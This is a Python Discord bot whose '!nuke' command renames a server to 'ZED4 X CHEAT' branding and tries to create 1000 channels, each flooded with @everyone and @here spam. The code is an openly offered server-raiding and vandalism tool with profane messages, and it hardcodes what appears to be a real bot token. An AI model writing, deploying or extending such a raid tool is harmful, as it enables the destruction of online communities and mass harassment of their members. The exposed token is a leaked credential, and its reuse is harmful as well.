import discord
from discord.ext import commands
import asyncio
import concurrent.futures

# Bot token (using the provided token)
TOKEN ="MTQwNDgwMzY1ODc4ODYzNDY2NA.GfrDz2.w7dHbkAEb_pR7Q3uzK1PPtP1xJw5UWasbS409c"
PREFIX ="!"

# Initialize bot with necessary intents
intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.message_content = True
bot = commands.Bot(command_prefix=PREFIX, intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user.name}. Ready to unleash fucking Armageddon!")

async def create_channel(guild, name, index):
    try:
        channel = await guild.create_text_channel(f"{name} {index+1}")
        # إرسال 5 رسائل في كل قناة
        for _ in range(5):
            await channel.send("ZED4 X CHEAT IS THE BEST @everyone @here")
        print(f"Created channel {index+1} and sent 5 messages!")
    except Exception as e:
        print(f"Error creating channel {index+1}: {e}")

@bot.command(name="nuke")
async def nuke_server(ctx):
    guild = ctx.guild
    if not guild:
        await ctx.send("Run this in a server, you chaotic fuck!")
        return

    # Change server name
    try:
        await guild.edit(name="TOPS L3O9DAAA [ ZED4  X  CHEAT ] ")
        await ctx.send("Server name annihilated to ZED4 X CHEAT! Chaos reigns! @everyone @here")
    except Exception as e:
        await ctx.send(f"Failed to rename server: {e}")

    # Create 1000 channels at lightning speed using thread pool
    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
        loop = asyncio.get_event_loop()
        tasks = [
            loop.run_in_executor(executor, lambda i=i: loop.create_task(create_channel(guild,"TOPS L3O9DAAA [ ZED4  X  CHEAT ]", i)))
            for i in range(1000)
        ]
        await asyncio.gather(*tasks, return_exceptions=True)

    await ctx.send("Nuke detonated! Server’s a fucking shrine to ZED4 X CHEAT! 😈 @everyone @here")

# Run the bot
bot.run(TOKEN)
